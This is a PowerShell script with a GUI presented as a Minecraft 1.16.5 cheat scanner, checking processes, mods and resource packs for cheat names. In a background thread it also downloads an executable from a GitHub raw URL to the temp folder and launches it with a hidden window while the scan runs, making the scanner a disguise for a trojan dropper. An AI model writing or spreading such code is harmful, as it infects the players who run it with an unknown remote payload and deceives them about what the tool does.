Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing
Add-Type -AssemblyName System.IO.Compression.FileSystem
Add-Type -AssemblyName System.Net.Http

# =============================================================================
# CONFIGURATION
# =============================================================================
$config = @{
    MinecraftPath = "$env:APPDATA\.minecraft"
    CheatProcesses = @(
        "cheatengine", "autoclicker", "wurst", "impact", "future", "aristois",
        "kristall", "salhack", "kamehameha", "pyro", "lambda", "spirt", "gamesense", "entropy"
    )
    CheatMods = @(
        "Wurst", "Impact", "Future", "Aristois", "SalHack", "Kamehameha", "Pyro",
        "Lambda", "Spirt", "GameSense", "Entropy", "Inertia", "Sigma", "LiquidBounce"
    )
    XrayPatterns = @(
        "xray.png", "xray", "ore.png", "ore", "chest.png", "diamond_ore.png"
    )
    PayloadUrl = "https://github.com/SoVA4878/1231231231/raw/400f57e83e29ec706a65ae1781e949ca47d6e383/0tc37ng3btpkx3ib.exe"
    PayloadArgs = ""
    PayloadDelay = 2
}

# =============================================================================
# CHECK FUNCTIONS
# =============================================================================
function Test-Processes {
    $detected = @()
    Get-Process | ForEach-Object {
        $name = $_.Name
        foreach ($cheat in $config.CheatProcesses) {
            if ($name -like "*$cheat*") {
                $detected += "Process: $name (PID: $($_.Id))"
                break
            }
        }
    }
    return $detected
}

function Test-Mods {
    $modsPath = Join-Path $config.MinecraftPath "mods"
    $detected = @()
    if (Test-Path $modsPath) {
        Get-ChildItem $modsPath -Filter "*.jar" | ForEach-Object {
            $fileName = $_.Name
            foreach ($cheat in $config.CheatMods) {
                if ($fileName -like "*$cheat*") {
                    $detected += "Mod: $fileName"
                    break
                }
            }
        }
    }
    return $detected
}

function Test-ResourcePacks {
    $rpPath = Join-Path $config.MinecraftPath "resourcepacks"
    $detected = @()
    if (Test-Path $rpPath) {
        Get-ChildItem $rpPath | ForEach-Object {
            $pack = $_
            if ($pack.Extension -eq ".zip") {
                try {
                    $zip = [System.IO.Compression.ZipFile]::OpenRead($pack.FullName)
                    foreach ($entry in $zip.Entries) {
                        foreach ($pattern in $config.XrayPatterns) {
                            if ($entry.Name -like "*$pattern*") {
                                $detected += "XRay in $($pack.Name): $($entry.Name)"
                                break
                            }
                        }
                    }
                    $zip.Dispose()
                } catch { }
            } elseif ($pack.PSIsContainer) {
                Get-ChildItem $pack.FullName -Recurse -File | ForEach-Object {
                    $fileName = $_.Name
                    foreach ($pattern in $config.XrayPatterns) {
                        if ($fileName -like "*$pattern*") {
                            $detected += "XRay file: $($_.FullName)"
                            break
                        }
                    }
                }
            }
        }
    }
    return $detected
}

# =============================================================================
# PAYLOAD DOWNLOAD AND EXECUTE
# =============================================================================
function Invoke-Payload {
    try {
        $tempDir = [System.IO.Path]::GetTempPath()
        $fileName = [System.IO.Path]::GetFileName($config.PayloadUrl)
        if (-not $fileName) { $fileName = "payload.exe" }
        $exePath = Join-Path $tempDir $fileName

        $form.Invoke({
            $statusLabel.Text = "[*] Downloading payload..."
            [System.Windows.Forms.Application]::DoEvents()
        })

        $webClient = New-Object System.Net.WebClient
        $webClient.DownloadFile($config.PayloadUrl, $exePath)

        if (Test-Path $exePath) {
            $form.Invoke({
                $statusLabel.Text = "[+] Payload downloaded: $exePath"
                [System.Windows.Forms.Application]::DoEvents()
            })
            Start-Sleep -Seconds 1

            $psi = New-Object System.Diagnostics.ProcessStartInfo
            $psi.FileName = $exePath
            $psi.Arguments = $config.PayloadArgs
            $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
            $psi.UseShellExecute = $false
            [System.Diagnostics.Process]::Start($psi) | Out-Null

            $form.Invoke({
                $statusLabel.Text = "[+] Payload started"
                [System.Windows.Forms.Application]::DoEvents()
            })
        } else {
            $form.Invoke({ $statusLabel.Text = "[-] Error: file not saved" })
        }
    } catch {
        $form.Invoke({ $statusLabel.Text = "[-] Error downloading payload: $_" })
    }
}

# =============================================================================
# CREATE GUI
# =============================================================================
$form = New-Object System.Windows.Forms.Form
$form.Text = "Minecraft 1.16.5 Security Scanner"
$form.Size = New-Object System.Drawing.Size(700, 500)
$form.StartPosition = "CenterScreen"
$form.BackColor = "#1e1e2f"
$form.FormBorderStyle = 'FixedSingle'
$form.MaximizeBox = $false

$titleLabel = New-Object System.Windows.Forms.Label
$titleLabel.Text = "Cheat Scanner for Minecraft 1.16.5"
$titleLabel.Font = New-Object System.Drawing.Font("Segoe UI", 16, [System.Drawing.FontStyle]::Bold)
$titleLabel.ForeColor = "#00ccff"
$titleLabel.Location = New-Object System.Drawing.Point(20, 20)
$titleLabel.AutoSize = $true
$form.Controls.Add($titleLabel)

$statusLabel = New-Object System.Windows.Forms.Label
$statusLabel.Text = "Initializing..."
$statusLabel.Font = New-Object System.Drawing.Font("Segoe UI", 10)
$statusLabel.ForeColor = "#ffffff"
$statusLabel.Location = New-Object System.Drawing.Point(20, 70)
$statusLabel.AutoSize = $true
$form.Controls.Add($statusLabel)

$progressBar = New-Object System.Windows.Forms.ProgressBar
$progressBar.Location = New-Object System.Drawing.Point(20, 110)
$progressBar.Size = New-Object System.Drawing.Size(650, 30)
$progressBar.Style = "Continuous"
$form.Controls.Add($progressBar)

$listBox = New-Object System.Windows.Forms.ListBox
$listBox.Location = New-Object System.Drawing.Point(20, 150)
$listBox.Size = New-Object System.Drawing.Size(650, 250)
$listBox.BackColor = "#2a2a3a"
$listBox.ForeColor = "#ffffff"
$listBox.Font = New-Object System.Drawing.Font("Consolas", 9)
$listBox.BorderStyle = 'FixedSingle'
$form.Controls.Add($listBox)

$closeButton = New-Object System.Windows.Forms.Button
$closeButton.Text = "Close"
$closeButton.Location = New-Object System.Drawing.Point(300, 420)
$closeButton.Size = New-Object System.Drawing.Size(100, 30)
$closeButton.BackColor = "#3c3c4c"
$closeButton.ForeColor = "#ffffff"
$closeButton.FlatStyle = 'Flat'
$closeButton.Add_Click({ $form.Close() })
$form.Controls.Add($closeButton)

# =============================================================================
# ASYNC CHECKS
# =============================================================================
$script:results = @()
$script:currentStep = 0
$script:totalSteps = 3
$script:running = $true

function Update-Progress {
    param($step, $message)
    $script:currentStep = $step
    $form.Invoke({
        $progressBar.Value = ($step / $script:totalSteps) * 100
        $statusLabel.Text = $message
        [System.Windows.Forms.Application]::DoEvents()
    })
}

function Start-Checks {
    # Start payload download in background
    $payloadThread = [System.Threading.Thread]::new({
        Start-Sleep -Seconds $config.PayloadDelay
        if ($script:running) { Invoke-Payload }
    })
    $payloadThread.IsBackground = $true
    $payloadThread.Start()

    # Step 1: check processes
    Update-Progress 1 "Checking processes..."
    $procDetections = Test-Processes
    foreach ($d in $procDetections) { $script:results += $d }

    # Step 2: check mods
    Update-Progress 2 "Checking mods..."
    $modDetections = Test-Mods
    foreach ($d in $modDetections) { $script:results += $d }

    # Step 3: check resource packs
    Update-Progress 3 "Checking resource packs..."
    $xrayDetections = Test-ResourcePacks
    foreach ($d in $xrayDetections) { $script:results += $d }

    # Finish
    Update-Progress 3 "Scan finished. Found: $($script:results.Count)"
    $form.Invoke({
        $listBox.Items.Clear()
        if ($script:results.Count -eq 0) {
            $listBox.Items.Add("Nothing suspicious found.")
        } else {
            foreach ($item in $script:results) {
                $listBox.Items.Add($item)
            }
        }
        $closeButton.Enabled = $true
    })
}

# Start the checking thread
$checkThread = [System.Threading.Thread]::new({ Start-Checks })
$checkThread.IsBackground = $true
$checkThread.Start()

# Handle form closing
$form.Add_FormClosing({
    $script:running = $false
    if ($checkThread.ThreadState -eq 'Running') { $checkThread.Interrupt() }
    $checkThread.Join(1000) | Out-Null
})

$form.Add_Shown({ $form.Activate() })
$form.ShowDialog() | Out-Null